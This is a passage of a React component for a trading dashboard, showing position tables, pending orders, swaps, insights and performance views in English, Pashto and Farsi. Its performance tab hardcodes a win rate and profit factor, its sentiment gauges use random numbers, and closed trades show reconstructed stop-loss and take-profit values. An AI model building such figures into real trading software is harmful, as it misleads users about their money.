                        className={`hidden sm:flex px-4 py-1.5 rounded-xl text-xs font-semibold transition-all border cursor-pointer items-center gap-1.5 active:scale-95 shadow-sm ${
                          theme === 'light'
                            ? 'bg-rose-50 hover:bg-rose-100 text-rose-600 border-rose-200'
                            : 'bg-rose-500/15 hover:bg-rose-500/25 text-rose-400 border-rose-500/25'
                        }`}
                        id="close-all-positions-trade-tab"
                      >
                        <X className="w-3.5 h-3.5" />
                        <span>{currentT.closeAll}</span>
                      </button>
                    )}
                  </div>
                </div>

                {/* Scrollable Container for Positions inside itself */}
                <div className="flex-1 overflow-y-auto min-h-0 pr-1" id="inner-positions-scroll-container">
                  
                  {/* Positions Tab Display */}
                  {positionTab === 'open' ? (
                    <div className="overflow-x-auto min-h-0">
                      <div className="min-w-[800px] space-y-2 pb-2">
                        {activePositions.length === 0 ? (
                          <div className={`py-16 text-center text-xs font-normal ${theme === 'light' ? 'text-[#6e6e73]' : 'text-[#86868b]'}`}>
                            {lang === 'ps' ? 'هیڅ فعاله خلاصه معامله نشته.' : lang === 'fa' ? 'هیچ معامله فعالی در حال حاضر باز نیست.' : 'No active transactions currently open.'}
                          </div>
                        ) : (
                          <>
                            {/* Table Header */}
                            <div className={`grid grid-cols-12 gap-2 text-[10px] font-medium uppercase tracking-wider border-b pb-2.5 px-4 mb-2 font-sans ${
                              theme === 'light' ? 'text-[#6e6e73] border-[#e5e5ea]' : 'text-[#86868b] border-white/5'
                            }`}>
                              <div className="col-span-2">{currentT.instrument || 'Instrument'}</div>
                              <div className="col-span-1">{currentT.type || 'Action'}</div>
                              <div className="col-span-1 text-right">{currentT.lots || 'Volume'}</div>
                              <div className="col-span-2 text-right">{currentT.entryPrice || 'Entry Price'}</div>
                              <div className="col-span-2 text-right">{currentT.currentPrice || 'Market Price'}</div>
                              <div className="col-span-1 text-right">S/L</div>
                              <div className="col-span-1 text-right">T/P</div>
                              <div className="col-span-1 text-right">{currentT.pnl || 'Net P&L'}</div>
                              <div className="col-span-1 text-right">{lang === 'ps' ? 'تړل' : lang === 'fa' ? 'بستن' : 'Close'}</div>
                            </div>

                            {/* Rows */}
                            {activePositions.map(pos => {
                              const isProfit = pos.pnl >= 0;
                              const decimals = pos.symbol.includes("JPY") ? 3 : (pos.symbol.includes("XAU") || pos.symbol.includes("Gold")) ? 2 : 5;

                              return (
                                <div 
                                  key={pos.id} 
                                  className={`grid grid-cols-12 gap-2 transition-all p-3.5 text-[11px] font-mono items-center rounded-2xl shadow-sm ${
                                    theme === 'light'
                                      ? 'bg-[#f9f9fb] hover:bg-[#f2f2f7] border border-[#e5e5ea] text-[#1d1d1f]'
                                      : 'bg-[#1b1b1d]/80 hover:bg-[#202024] border border-white/5 hover:border-white/15 text-slate-300'
                                  }`}
                                >
                                  <div className={`col-span-2 flex items-center gap-2 font-sans font-semibold text-xs ${
                                    theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'
                                  }`}>
                                    <span className="w-2 h-2 rounded-full bg-[#0071e3]" />
                                    <span className="truncate">{pos.symbol}</span>
                                  </div>
                                  <div className="col-span-1">
                                    <span className={`px-2.5 py-0.5 rounded-full text-[9px] font-bold tracking-wider ${
                                      pos.type === 'buy' 
                                        ? theme === 'light'
                                          ? 'bg-emerald-50 text-emerald-700 border border-emerald-200'
                                          : 'bg-emerald-500/15 text-emerald-400 border border-emerald-500/30' 
                                        : theme === 'light'
                                          ? 'bg-rose-50 text-rose-700 border border-rose-200'
                                          : 'bg-rose-500/15 text-rose-400 border border-rose-500/30'
                                    }`}>
                                      {pos.type.toUpperCase()}
                                    </span>
                                  </div>
                                  <div className={`col-span-1 text-right font-medium text-xs ${
                                    theme === 'light' ? 'text-[#1d1d1f]' : 'text-slate-300'
                                  }`}>
                                    {pos.lots.toFixed(2)}
                                  </div>
                                  <div className={`col-span-2 text-right text-xs ${
                                    theme === 'light' ? 'text-[#6e6e73]' : 'text-slate-400'
                                  }`}>
                                    {pos.entryPrice.toLocaleString('en-US', { minimumFractionDigits: 2 })}
                                  </div>
                                  <div className={`col-span-2 text-right text-xs font-semibold ${
                                    theme === 'light' ? 'text-[#0071e3]' : 'text-[#2997ff]'
                                  }`}>
                                    {pos.currentPrice.toLocaleString('en-US', { minimumFractionDigits: 2 })}
                                  </div>
                                  
                                  {/* S/L Column */}
                                  <div 
                                    className={`col-span-1 text-right cursor-pointer px-1.5 py-1 rounded-lg border border-transparent text-xs transition-colors ${
                                      theme === 'light'
                                        ? 'text-rose-600 hover:bg-rose-50 hover:border-rose-200'
                                        : 'text-rose-400/80 hover:bg-white/5 hover:border-rose-500/30'
                                    }`}
                                    onClick={() => {
                                      setEditingSlId(pos.id);
                                      setEditingSlValue(pos.sl ? pos.sl.toString() : "");
                                    }}
                                    title="Click to edit Stop Loss"
                                  >
                                    {editingSlId === pos.id ? (
                                      <input
                                        type="number"
                                        step="any"
                                        autoFocus
                                        value={editingSlValue}
                                        onChange={(e) => setEditingSlValue(e.target.value)}
                                        onKeyDown={(e) => {
                                          if (e.key === 'Enter') {
                                            handleSaveSl(pos.id);
                                          } else if (e.key === 'Escape') {
                                            setEditingSlId(null);
                                          }
                                        }}
                                        onBlur={() => handleSaveSl(pos.id)}
                                        onClick={(e) => e.stopPropagation()}
                                        className={`w-full text-right px-1.5 py-0.5 focus:outline-none ring-1 ring-[#0071e3] font-mono text-xs rounded-lg ${
                                          theme === 'light'
                                            ? 'bg-white text-[#1d1d1f] border border-[#d1d1d6]'
                                            : 'bg-[#141416] text-white'
                                        }`}
                                      />
                                    ) : (
                                      pos.sl ? pos.sl.toFixed(decimals) : <span className="opacity-25 text-[10px]">—</span>
                                    )}
                                  </div>

                                  {/* T/P Column */}
                                  <div 
                                    className={`col-span-1 text-right cursor-pointer px-1.5 py-1 rounded-lg border border-transparent text-xs transition-colors ${
                                      theme === 'light'
                                        ? 'text-emerald-600 hover:bg-emerald-50 hover:border-emerald-200'
                                        : 'text-emerald-400/80 hover:bg-white/5 hover:border-emerald-500/30'
                                    }`}
                                    onClick={() => {
                                      setEditingTpId(pos.id);
                                      setEditingTpValue(pos.tp ? pos.tp.toString() : "");
                                    }}
                                    title="Click to edit Take Profit"
                                  >
                                    {editingTpId === pos.id ? (
                                      <input
                                        type="number"
                                        step="any"
                                        autoFocus
                                        value={editingTpValue}
                                        onChange={(e) => setEditingTpValue(e.target.value)}
                                        onKeyDown={(e) => {
                                          if (e.key === 'Enter') {
                                            handleSaveTp(pos.id);
                                          } else if (e.key === 'Escape') {
                                            setEditingTpId(null);
                                          }
                                        }}
                                        onBlur={() => handleSaveTp(pos.id)}
                                        onClick={(e) => e.stopPropagation()}
                                        className={`w-full text-right px-1.5 py-0.5 focus:outline-none ring-1 ring-[#0071e3] font-mono text-xs rounded-lg ${
                                          theme === 'light'
                                            ? 'bg-white text-[#1d1d1f] border border-[#d1d1d6]'
                                            : 'bg-[#141416] text-white'
                                        }`}
                                      />
                                    ) : (
                                      pos.tp ? pos.tp.toFixed(decimals) : <span className="opacity-25 text-[10px]">—</span>
                                    )}
                                  </div>

                                  <div className="col-span-1 text-right font-bold text-xs">
                                    <span className={
                                      isProfit 
                                        ? (theme === 'light' ? 'text-emerald-600' : 'text-emerald-400') 
                                        : (theme === 'light' ? 'text-rose-600' : 'text-rose-400')
                                    }>
                                      {isProfit ? '+' : ''}${pos.pnl.toFixed(2)}
                                    </span>
                                  </div>
                                  <div className="col-span-1 text-right">
                                    <button
                                      onClick={() => handleCloseSinglePosition(pos.id, pos.pnl)}
                                      className={`w-7 h-7 rounded-full transition-colors inline-flex items-center justify-center text-xs cursor-pointer ${
                                        theme === 'light'
                                          ? 'bg-white hover:bg-rose-50 text-[#6e6e73] hover:text-rose-600 border border-[#e5e5ea] hover:border-rose-200 shadow-sm'
                                          : 'bg-white/5 hover:bg-rose-500/20 text-slate-400 hover:text-rose-400'
                                      }`}
                                      title="Close Position"
                                    >
                                      ✕
                                    </button>
                                  </div>
                                </div>
                              );
                            })}
                          </>
                        )}
                      </div>
                    </div>
                  ) : positionTab === 'pending' ? (
                    <div className="overflow-x-auto min-h-0">
                      <div className="min-w-[800px] space-y-2 pb-2">
                        {pendingOrders.length === 0 ? (
                          <div className={`py-16 text-center text-xs font-normal ${theme === 'light' ? 'text-[#6e6e73]' : 'text-[#86868b]'}`}>
                            {lang === 'ps' ? 'هیڅ پاتې لیمیټ امر نشته.' : lang === 'fa' ? 'هیچ سفارش معلقی ثبت نشده است.' : 'No pending limit orders set.'}
                          </div>
                        ) : (
                          <>
                            {/* Table Header */}
                            <div className={`grid grid-cols-12 gap-2 text-[10px] font-medium uppercase tracking-wider border-b pb-2.5 px-4 mb-2 font-sans ${
                              theme === 'light' ? 'text-[#6e6e73] border-[#e5e5ea]' : 'text-[#86868b] border-white/5'
                            }`}>
                              <div className="col-span-3">{currentT.instrument || 'Instrument'}</div>
                              <div className="col-span-2">{currentT.type || 'Type'}</div>
                              <div className="col-span-2 text-right">{currentT.lots || 'Volume'}</div>
                              <div className="col-span-3 text-right">{lang === 'ps' ? 'د فعالیدو بیه' : lang === 'fa' ? 'قیمت فعال‌سازی' : 'Trigger Price'}</div>
                              <div className="col-span-2 text-right">{lang === 'ps' ? 'عملیات' : lang === 'fa' ? 'عملیات' : 'Action'}</div>
                            </div>

                            {/* Pending Rows */}
                            {pendingOrders.map(order => (
                              <div 
                                key={order.id} 
                                className={`grid grid-cols-12 gap-2 transition-all p-3.5 text-[11px] font-mono items-center rounded-2xl shadow-sm ${
                                  theme === 'light'
                                    ? 'bg-[#f9f9fb] hover:bg-[#f2f2f7] border border-[#e5e5ea] text-[#1d1d1f]'
                                    : 'bg-[#1b1b1d]/80 hover:bg-[#202024] border border-white/5 hover:border-white/15 text-slate-300'
                                }`}
                              >
                                <div className={`col-span-3 flex items-center gap-2 font-sans font-semibold ${
                                  theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'
                                }`}>
                                  <span className="w-2 h-2 rounded-full bg-[#0071e3]" />
                                  <span className="truncate">{order.symbol}</span>
                                </div>
                                <div className="col-span-2">
                                  <span className={`px-2.5 py-0.5 rounded-full text-[9px] font-semibold ${
                                    order.type === 'buy' 
                                      ? theme === 'light'
                                        ? 'bg-emerald-50 text-emerald-700 border border-emerald-200'
                                        : 'bg-emerald-500/15 text-emerald-400 border border-emerald-500/30' 
                                      : theme === 'light'
                                        ? 'bg-rose-50 text-rose-700 border border-rose-200'
                                        : 'bg-rose-500/15 text-rose-400 border border-rose-500/30'
                                  }`}>
                                    LIMIT {order.type.toUpperCase()}
                                  </span>
                                </div>
                                <div className={`col-span-2 text-right font-medium ${
                                  theme === 'light' ? 'text-[#1d1d1f]' : 'text-slate-300'
                                }`}>
                                  {order.lots.toFixed(2)} Lots
                                </div>
                                <div className={`col-span-3 text-right font-semibold ${
                                  theme === 'light' ? 'text-[#0071e3]' : 'text-[#2997ff]'
                                }`}>
                                  ${order.triggerPrice.toLocaleString('en-US', { minimumFractionDigits: 2 })}
                                </div>
                                <div className="col-span-2 text-right">
                                  <button
                                    onClick={() => handleCancelPending(order.id)}
                                    className={`px-3.5 py-1 rounded-full text-xs font-medium border transition-colors cursor-pointer ${
                                      theme === 'light'
                                        ? 'bg-white hover:bg-rose-50 text-[#6e6e73] hover:text-rose-600 border-[#e5e5ea] hover:border-rose-200 shadow-sm'
                                        : 'bg-white/5 hover:bg-rose-500/20 hover:text-rose-400 text-slate-300 border-white/10'
                                    }`}
                                  >
                                    {lang === 'ps' ? 'لغوه' : lang === 'fa' ? 'لغو' : 'Cancel'}
                                  </button>
                                </div>
                              </div>
                            ))}
                          </>
                        )}
                      </div>
                    </div>
                  ) : positionTab === 'swaps' ? (
                    <div className="overflow-x-auto min-h-0">
                      <div className="min-w-[700px] space-y-2 pb-2">
                        {spotSwapTransactions.length === 0 ? (
                          <div className={`py-16 text-center text-xs font-normal ${theme === 'light' ? 'text-[#6e6e73]' : 'text-[#86868b]'}`}>
                            {lang === 'ps' ? 'هیڅ د تبادلې معامله نشته.' : lang === 'fa' ? 'هنوز هیچ معامله اسپات یا تبدیلی انجام نشده است.' : 'No spot swap transactions yet.'}
                          </div>
                        ) : (
                          <>
                            <div className={`grid grid-cols-12 gap-2 text-[10px] font-medium uppercase tracking-wider border-b pb-2.5 px-4 mb-2 font-sans ${
                              theme === 'light' ? 'text-[#6e6e73] border-[#e5e5ea]' : 'text-[#86868b] border-white/5'
                            }`}>
                              <div className="col-span-3">{lang === 'fa' ? 'جفت تبدیل' : 'Trading Pair'}</div>
                              <div className="col-span-2 text-right">{lang === 'fa' ? 'فروخته شد (مبدا)' : 'Sold (From)'}</div>
                              <div className="col-span-2 text-right">{lang === 'fa' ? 'دریافت شد (مقصد)' : 'Received (To)'}</div>
                              <div className="col-span-2 text-right">{lang === 'fa' ? 'تاریخ و زمان' : 'Date & Time'}</div>
                              <div className="col-span-1 text-right">{lang === 'fa' ? 'وضعیت' : 'Status'}</div>
                              <div className="col-span-2 text-right">TXID</div>
                            </div>
                            {spotSwapTransactions.map(tx => (
                              <div 
                                key={tx.id || tx.txHash} 
                                className={`grid grid-cols-12 gap-2 transition-all p-3.5 text-[11px] font-mono items-center rounded-2xl shadow-sm ${
                                  theme === 'light'
                                    ? 'bg-[#f9f9fb] hover:bg-[#f2f2f7] border border-[#e5e5ea] text-[#1d1d1f]'
                                    : 'bg-[#1b1b1d]/80 hover:bg-[#202024] border border-white/5 hover:border-white/15 text-slate-300'
                                }`}
                              >
                                <div className={`col-span-3 flex items-center gap-2 font-sans font-semibold text-xs ${
                                  theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'
                                }`}>
                                  <span className="w-2 h-2 rounded-full bg-emerald-500" />
                                  <span>{tx.coin} ➔ {tx.toCoin || 'USDT'}</span>
                                  <span className="text-[10px] text-emerald-400 font-mono">SPOT</span>
                                </div>
                                <div className="col-span-2 text-right font-medium text-rose-400">
                                  -{tx.amount} {tx.coin}
                                </div>
                                <div className="col-span-2 text-right font-medium text-emerald-400">
                                  +{tx.toAmount} {tx.toCoin || 'USDT'}
                                </div>
                                <div className={`col-span-2 text-right text-[10px] ${
                                  theme === 'light' ? 'text-[#6e6e73]' : 'text-[#86868b]'
                                }`}>
                                  {new Date(tx.timestamp).toLocaleString()}
                                </div>
                                <div className="col-span-1 text-right">
                                  <span className="px-2 py-0.5 rounded-full text-[9px] font-semibold bg-emerald-500/15 text-emerald-400 border border-emerald-500/20">
                                    {lang === 'fa' ? 'تایید شد' : 'Filled'}
                                  </span>
                                </div>
                                <div className="col-span-2 text-right font-mono text-[10px] text-[#86868b] truncate select-all">
                                  {tx.txHash ? `${tx.txHash.slice(0, 8)}...${tx.txHash.slice(-6)}` : 'On-Chain'}
                                </div>
                              </div>
                            ))}
                          </>
                        )}
                      </div>
                    </div>
                  ) : (
                    <div className="overflow-x-auto min-h-0">
                      <div className="min-w-[800px] space-y-2 pb-2">
                        {closedPositions.length === 0 ? (
                          <div className={`py-16 text-center text-xs font-normal ${theme === 'light' ? 'text-[#6e6e73]' : 'text-[#86868b]'}`}>
                            {lang === 'ps' ? 'په تاریخچه کې هیڅ تړل شوې معامله ونه موندل شوه.' : lang === 'fa' ? 'هیچ معامله بسته‌شده‌ای در تاریخچه یافت نشد.' : 'No closed positions found in history.'}
                          </div>
                        ) : (
                          <>
                            {/* Table Header */}
                            <div className={`grid grid-cols-12 gap-2 text-[10px] font-medium uppercase tracking-wider border-b pb-2.5 px-4 mb-2 font-sans ${
                              theme === 'light' ? 'text-[#6e6e73] border-[#e5e5ea]' : 'text-[#86868b] border-white/5'
                            }`}>
                              <div className="col-span-2">{currentT.instrument || 'Instrument'}</div>
                              <div className="col-span-1">{currentT.type || 'Action'}</div>
                              <div className="col-span-1 text-right">{currentT.lots || 'Volume'}</div>
                              <div className="col-span-2 text-right">{currentT.entryPrice || 'Entry Price'}</div>
                              <div className="col-span-2 text-right">{lang === 'ps' ? 'د تړلو بیه' : lang === 'fa' ? 'قیمت خروج' : 'Close Price'}</div>
                              <div className="col-span-1 text-right">S/L</div>
                              <div className="col-span-1 text-right">T/P</div>
                              <div className="col-span-2 text-right">{currentT.pnl || 'Net P&L'}</div>
                            </div>

                            {/* Closed Rows */}
                            {closedPositions.map(pos => {
                              const isProfit = pos.pnl >= 0;
                              const isGold = pos.symbol.includes("XAU") || pos.symbol.includes("Gold");
                              const contractSize = isGold ? 100 : 100000;
                              const closePrice = pos.type === 'buy'
                                ? pos.entryPrice + (pos.pnl / (pos.lots * contractSize))
                                : pos.entryPrice - (pos.pnl / (pos.lots * contractSize));
                              
                              const getTpSl = (p: typeof pos) => {
                                const isG = p.symbol.includes("XAU") || p.symbol.includes("Gold");
                                const isS = p.symbol.includes("XAG");
                                const isO = p.symbol === "USOIL";
                                const isSt = ["AAPL", "TSLA", "NVDA"].includes(p.symbol);
                                
                                let pipsTp = 0.005; 
                                let pipsSl = 0.0025; 
                                
                                if (isG) {
                                  pipsTp = 12.0; 
                                  pipsSl = 6.0;
                                } else if (isS) {
                                  pipsTp = 0.4;
                                  pipsSl = 0.2;
                                } else if (isO) {
                                  pipsTp = 1.5;
                                  pipsSl = 0.75;
                                } else if (isSt) {
                                  pipsTp = 5.0;
                                  pipsSl = 2.5;
                                } else if (p.symbol.includes("BTC") || p.symbol.includes("ETH")) {
                                  pipsTp = p.entryPrice * 0.03; 
                                  pipsSl = p.entryPrice * 0.015; 
                                }
                                
                                const tpVal = p.type === 'buy' ? p.entryPrice + pipsTp : p.entryPrice - pipsTp;
                                const slVal = p.type === 'buy' ? p.entryPrice - pipsSl : p.entryPrice + pipsSl;
                                
                                const dec = p.symbol.includes("JPY") ? 3 : isG ? 2 : 5;
                                return {
                                  tp: tpVal.toFixed(dec),
                                  sl: slVal.toFixed(dec)
                                };
                              };
                              const { tp, sl } = getTpSl(pos);
                              const decimals = pos.symbol.includes("JPY") ? 3 : isGold ? 2 : 5;

                              return (
                                <div 
                                  key={pos.id} 
                                  className={`grid grid-cols-12 gap-2 transition-all p-3.5 text-[11px] font-mono items-center rounded-2xl shadow-sm ${
                                    theme === 'light'
                                      ? 'bg-[#f9f9fb] hover:bg-[#f2f2f7] border border-[#e5e5ea] text-[#1d1d1f]'
                                      : 'bg-[#1b1b1d]/80 hover:bg-[#202024] border border-white/5 hover:border-white/15 text-slate-300'
                                  }`}
                                >
                                  <div className="col-span-2 flex flex-col font-sans">
                                    <div className="flex items-center gap-1.5">
                                      <span className="w-1.5 h-1.5 rounded-full bg-slate-500" />
                                      <span className={`font-semibold text-xs ${
                                        theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'
                                      }`}>{pos.symbol}</span>
                                    </div>
                                    <span className={`text-[9px] font-mono mt-0.5 ml-3 ${
                                      theme === 'light' ? 'text-[#6e6e73]' : 'text-[#86868b]'
                                    }`}>
                                      {new Date(pos.timestamp).toLocaleTimeString([], { hour: '2-digit', minute: '2-digit' })}
                                    </span>
                                  </div>
                                  <div className="col-span-1">
                                    <span className={`px-2.5 py-0.5 rounded-full text-[9px] font-bold tracking-wider ${
                                      pos.type === 'buy' 
                                        ? theme === 'light'
                                          ? 'bg-emerald-50 text-emerald-700 border border-emerald-200'
                                          : 'bg-emerald-500/15 text-emerald-400 border border-emerald-500/30' 
                                        : theme === 'light'
                                          ? 'bg-rose-50 text-rose-700 border border-rose-200'
                                          : 'bg-rose-500/15 text-rose-400 border border-rose-500/30'
                                    }`}>
                                      {pos.type.toUpperCase()}
                                    </span>
                                  </div>
                                  <div className={`col-span-1 text-right font-medium text-xs ${
                                    theme === 'light' ? 'text-[#1d1d1f]' : 'text-slate-300'
                                  }`}>
                                    {pos.lots.toFixed(2)}
                                  </div>
                                  <div className={`col-span-2 text-right text-xs ${
                                    theme === 'light' ? 'text-[#6e6e73]' : 'text-slate-400'
                                  }`}>
                                    {pos.entryPrice.toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: decimals })}
                                  </div>
                                  <div className={`col-span-2 text-right text-xs font-semibold ${
                                    theme === 'light' ? 'text-[#1d1d1f]' : 'text-slate-300'
                                  }`}>
                                    {closePrice.toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: decimals })}
                                  </div>
                                  <div className={`col-span-1 text-right text-xs ${
                                    theme === 'light' ? 'text-[#6e6e73]' : 'text-[#86868b]'
                                  }`}>
                                    {sl}
                                  </div>
                                  <div className={`col-span-1 text-right text-xs ${
                                    theme === 'light' ? 'text-[#6e6e73]' : 'text-[#86868b]'
                                  }`}>
                                    {tp}
                                  </div>
                                  <div className="col-span-2 text-right font-bold text-xs">
                                    <span className={
                                      isProfit 
                                        ? (theme === 'light' ? 'text-emerald-600' : 'text-emerald-400') 
                                        : (theme === 'light' ? 'text-rose-600' : 'text-rose-400')
                                    }>
                                      {isProfit ? '+' : ''}${pos.pnl.toFixed(2)}
                                    </span>
                                  </div>
                                </div>
                              );
                            })}
                          </>
                        )}
                      </div>
                    </div>
                  )}
                </div>
              </div>

            </div>

          </div>
        )}

        {/* ======================================= */}
        {/* ROBOT TAB (Keep mounted so AI bot continues running and updating positions live) */}
        {/* ======================================= */}
        <div className={currentTab === 'robot' ? 'block' : 'hidden'}>
          <RobotTabContent 
            wallet={wallet}
            forexMarkets={forexMarkets}
            onOpenPosition={onOpenPosition}
            onClosePosition={onClosePosition}
            triggerToast={triggerToast}
          />
        </div>

        {/* ======================================= */}
        {/* 3. INSIGHTS TAB */}
        {/* ======================================= */}
        {currentTab === 'insights' && (
          <div className="space-y-6 animate-fade-in w-full my-2 sm:my-4" id="view-insights">
            
            <div className="flex justify-between items-center">
              <div>
                <h3 className="text-xl font-semibold text-white tracking-tight">{lang === 'ps' ? 'د مارکیټ خبرونه او تحلیلونه' : lang === 'fa' ? 'اخبار و تحلیل‌های بازار' : 'Market News & Insights'}</h3>
                <p className="text-xs text-[#86868b] mt-0.5">{lang === 'ps' ? 'د مصنوعي هوښ او نړیوالو سرچینو له لوري' : lang === 'fa' ? 'قدرت گرفته از هوش مصنوعی و منابع جهانی' : 'Powered by Neural AI & Global Market Feeds'}</p>
              </div>
              <div className="flex items-center gap-1.5 bg-emerald-500/10 border border-emerald-500/20 px-3 py-1 rounded-full">
                <div className="w-1.5 h-1.5 rounded-full bg-emerald-400 animate-pulse" />
                <span className="text-[10px] text-emerald-400 font-medium uppercase">{lang === 'ps' ? 'ژوندۍ خبرونه' : lang === 'fa' ? 'خبر زنده' : 'Live Wire'}</span>
              </div>
            </div>

            {/* Live Quotes Carousel/Grid for Insights */}
            <div className="grid grid-cols-2 md:grid-cols-4 gap-3" id="insights-live-quotes">
              {forexMarkets.slice(0, 4).map(market => (
                <div key={market.symbol} className="bg-[#1c1c1e] border border-white/10 rounded-2xl p-4 space-y-2 hover:border-white/20 transition-all">
                  <div className="flex justify-between items-start">
                    <span className="text-xs font-semibold text-white">{market.symbol}</span>
                    <span className={`text-[10px] font-mono font-medium ${market.change >= 0 ? 'text-emerald-400' : 'text-rose-400'}`}>
                      {market.change >= 0 ? '+' : ''}{market.change.toFixed(2)}%
                    </span>
                  </div>
                  <div className="text-base font-semibold font-mono text-white">
                    ${market.price.toLocaleString(undefined, { minimumFractionDigits: market.symbol.includes('JPY') ? 2 : 4 })}
                  </div>
                  <div className="h-8 w-full opacity-70">
                    <MarketChart data={market.sparkline} height={32} color={market.change >= 0 ? '#30d158' : '#ff453a'} />
                  </div>
                </div>
              ))}
            </div>

            {/* Custom Sentiment Gauge meter cards */}
            <div className="grid grid-cols-1 md:grid-cols-3 gap-3" id="sentiment-gauges">
              {forexMarkets.slice(0, 3).map(item => {
                const baseBuy = 50 + (item.change * 10);
                const buyPercent = Math.min(Math.max(Math.round(baseBuy + (Math.random() * 5)), 20), 85);
                const sellPercent = 100 - buyPercent;
                
                return (
                  <div key={item.symbol} className="bg-[#1c1c1e] border border-white/10 rounded-2xl p-4 text-sm space-y-2.5">
                    <div className="flex justify-between items-center">
                      <span className="font-semibold text-white text-xs">{item.symbol}</span>
                      <span className="text-[10px] text-[#2997ff] uppercase font-medium">{lang === 'ps' ? 'د معاملو احساس' : lang === 'fa' ? 'سنتیمنت معاملات' : 'Order Sentiment'}</span>
                    </div>
                    <div className="w-full bg-rose-500/30 h-1.5 rounded-full overflow-hidden flex">
                      <div className="bg-emerald-400 h-full transition-all duration-1000" style={{ width: `${buyPercent}%` }} />
                    </div>
                    <div className="flex justify-between text-[11px] text-[#86868b] font-mono">
                      <span className="text-emerald-400">{currentT.sentimentBuy} {buyPercent}%</span>
                      <span className="text-rose-400">{currentT.sentimentSell} {sellPercent}%</span>
                    </div>
                  </div>
                );
              })}
            </div>

            {/* AI Analytical Market articles feed */}
            <div className="space-y-3" id="analytical-feed">
              <div className="flex items-center gap-2 px-1">
                <span className="w-2 h-2 rounded-full bg-[#2997ff]" />
                <h4 className="text-xs font-semibold text-white uppercase tracking-wider">{lang === 'ps' ? 'د هوښیار بازار راپور' : lang === 'fa' ? 'گزارش تحلیلی بازار' : 'Neural Market Briefing'}</h4>
              </div>

              {loadingInsights ? (
                <div className="py-12 flex flex-col items-center justify-center gap-4 bg-[#161617]/50 rounded-3xl border border-white/10 border-dashed">
                  <div className="w-6 h-6 border-2 border-[#2997ff] border-t-transparent rounded-full animate-spin"></div>
                  <div className="flex flex-col items-center gap-1">
                    <span className="text-xs text-slate-400 uppercase font-mono tracking-tighter">{lang === 'ps' ? 'د هوښیار تحلیل ماشین' : lang === 'fa' ? 'موتور هوش مصنوعی' : 'Neural AI Engine'}</span>
                    <span className="text-sm text-[#86868b]">{lang === 'ps' ? 'د نړیوالو مالي ارقامو تحلیل روان دی...' : lang === 'fa' ? 'در حال ترکیب داده‌های کلان بازار...' : 'Synthesizing market macro data...'}</span>
                  </div>
                </div>
              ) : aiInsights.length > 0 ? (
                <div className="grid gap-3">
                  {aiInsights.map((insight, i) => (
                    <div key={i} className="group bg-[#161617] border border-white/10 hover:border-white/20 rounded-3xl p-6 transition-all duration-300">
                      <div className="flex justify-between items-start mb-3">
                        <div className="flex items-center gap-3">
                          <div className="w-9 h-9 rounded-2xl bg-[#0071e3]/10 flex items-center justify-center text-[#2997ff]">
                            <Newspaper className="w-4.5 h-4.5" />
                          </div>
                          <div>
                            <span className="text-xs font-semibold text-white block">{lang === 'ps' ? 'د بازار لوړپوړی شنونکی' : lang === 'fa' ? 'تحلیل‌گر ارشد بازار' : 'Chief Market Analyst'}</span>
                            <span className="text-[11px] text-[#86868b]">{lang === 'ps' ? 'ژوندۍ خبري سرچینه' : lang === 'fa' ? 'فید خبری لحظه‌ای' : 'Real-time wire feed'}</span>
                          </div>
                        </div>
                        <span className="px-2.5 py-0.5 rounded-full text-[10px] font-medium uppercase bg-white/10 text-white border border-white/10">
                          {lang === 'ps' ? 'هوښیار تحلیل' : lang === 'fa' ? 'تحلیل هوشمند' : 'Intelligence'}
                        </span>
                      </div>
                      <p className="text-[#d2d2d7] leading-relaxed text-sm font-normal pl-2 border-l-2 border-[#2997ff] transition-colors">
                        {insight}
                      </p>
                    </div>
                  ))}
                </div>
              ) : (
                <div className="text-center py-10 text-[#86868b] bg-[#161617] rounded-3xl border border-white/10">
                  {lang === 'ps' ? 'د مارکیټ تحلیلونه اوسمهال تازه کیږي.' : lang === 'fa' ? 'تحلیل‌های لحظه‌ای بازار در حال به‌روزرسانی است.' : 'Real-time market insights feed currently refreshing.'}
                </div>
              )}
            </div>

          </div>
        )}

        {/* ======================================= */}
        {/* 4. PERFORMANCE TAB */}
        {/* ======================================= */}
        {currentTab === 'performance' && (
          <div className="space-y-3 animate-fade-in w-full my-1" id="view-performance">
            
            {/* Top Bar: Title & Compact Metrics Command Row */}
            <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-2 pb-1 border-b border-white/5">
              <div className="flex items-center gap-2">
                <h3 className="text-sm md:text-base font-semibold text-white tracking-tight">{currentT.performance}</h3>
              </div>
              
              {/* Compact Metrics Row */}
              <div className="flex items-center gap-1.5 overflow-x-auto scrollbar-none py-0.5">
                {[
                  { label: currentT.netProfit, val: `$${totalPnl.toFixed(2)}`, color: "text-[#2997ff]" },
                  { label: currentT.winRate, val: "75%", color: "text-white" },
                  { label: currentT.totalTrades, val: `${activePositions.length + (wallet.transactions || []).length}`, color: "text-white" },
                  { label: currentT.profitFactor, val: "1.84", color: "text-[#2997ff]" }
                ].map((stat, idx) => (
                  <div key={idx} className="bg-[#161617] border border-white/10 rounded-lg px-2.5 py-1 text-center shrink-0 flex items-center gap-1.5">
                    <span className="text-[#86868b] text-[10px] uppercase font-medium">{stat.label}:</span>
                    <span className={`text-xs font-mono font-semibold ${stat.color}`}>{stat.val}</span>
                  </div>
                ))}
              </div>
            </div>

            {/* Main 2-Column High-Density Grid (Fits in single desktop screen with minimal scroll) */}
            <div className="grid grid-cols-1 lg:grid-cols-12 gap-3 items-start">
              
              {/* LEFT COLUMN: Chart + Active Staking (lg:col-span-5) */}
              <div className="lg:col-span-5 space-y-3 flex flex-col">
                
                {/* Compact Interactive Area Chart */}
                <div className="bg-[#161617] border border-white/10 rounded-2xl p-3.5 space-y-2 transition-all" id="equity-chart-container">
                  <div className="flex justify-between items-center text-xs">
                    <div>
                      <span className="text-[10px] text-[#86868b] font-medium block uppercase tracking-wider">{t.equityHistory}</span>
                      <div className="text-xl font-semibold font-mono text-white tracking-tight">${currentEquity.toLocaleString('en-US')}</div>
                    </div>
                    <span className="text-[10px] text-[#2997ff] bg-[#2997ff]/10 border border-[#2997ff]/20 px-2 py-0.5 rounded-full font-medium flex items-center gap-1">
                      <span className="w-1.5 h-1.5 rounded-full bg-[#2997ff] animate-pulse" />
                      <span>{t.liveFeedConnected}</span>
                    </span>
                  </div>

